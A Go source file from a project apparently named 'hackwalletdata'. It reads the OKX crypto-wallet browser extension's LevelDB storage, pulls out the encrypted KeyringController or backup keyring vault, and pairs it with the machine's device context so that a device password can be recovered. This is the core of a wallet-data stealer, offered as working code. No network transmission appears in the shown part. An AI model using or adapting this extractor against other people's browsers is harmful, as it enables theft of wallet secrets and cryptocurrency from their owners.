package okx

import (
	"encoding/json"
	"encoding/json/jsontext"
	"errors"
	"fmt"

	"github.com/syndtr/goleveldb/leveldb"

	"github.com/slimwang/hackwalletdata/internal/browser"
	"github.com/slimwang/hackwalletdata/internal/vault"
)

const (
	Name        = "okx"
	ExtensionID = "mcohilncbfahbmgdjkbpemcciiolgcge"
	Storage     = browser.LocalExtensionSettings
	Format      = "okx-keyring-controller-v2"
)

var controllerKeys = []string{"KeyringController", "backupKeyring"}

func Extract(db *leveldb.DB) ([]jsontext.Value, []error, error) {
	storageKey, controller, err := readController(db)
	if err != nil {
		return nil, nil, err
	}
	device, deviceErr := currentDeviceContext()
	raw, err := json.Marshal(envelope{StorageKey: storageKey, KeyringController: controller, DeviceContext: device})
	if err != nil {
		return nil, nil, err
	}
	parsed, err := parse(raw)
	if err != nil {
		return nil, nil, err
	}
	if _, err := parsed.devicePassword(); err != nil {
		if deviceErr != nil {
			return nil, nil, fmt.Errorf("%w: %w", err, deviceErr)
		}
		return nil, nil, err
	}
	return []jsontext.Value{raw}, nil, nil
}

func readController(db *leveldb.DB) (string, json.RawMessage, error) {
	var lastErr error
	for _, key := range controllerKeys {
		value, err := db.Get([]byte(key), nil)
		if errors.Is(err, leveldb.ErrNotFound) {
			continue
		}
		if err != nil {
			return "", nil, fmt.Errorf("read %s: %w", key, err)
		}
		var controller keyringController
		if err := json.Unmarshal(value, &controller); err != nil {
			lastErr = fmt.Errorf("parse %s: %w", key, err)
			continue
		}
		if _, err := controller.vaultV2(); err != nil {
			lastErr = fmt.Errorf("%s: %w", key, err)
			continue
		}
		return key, value, nil
	}
	if lastErr != nil {
		return "", nil, lastErr
	}
	return "", nil, fmt.Errorf("%w: no KeyringController or backupKeyring entry", vault.ErrNotFound)
}

func Parse(raw jsontext.Value) (vault.Encrypted, error) {
	return parse(raw)
}
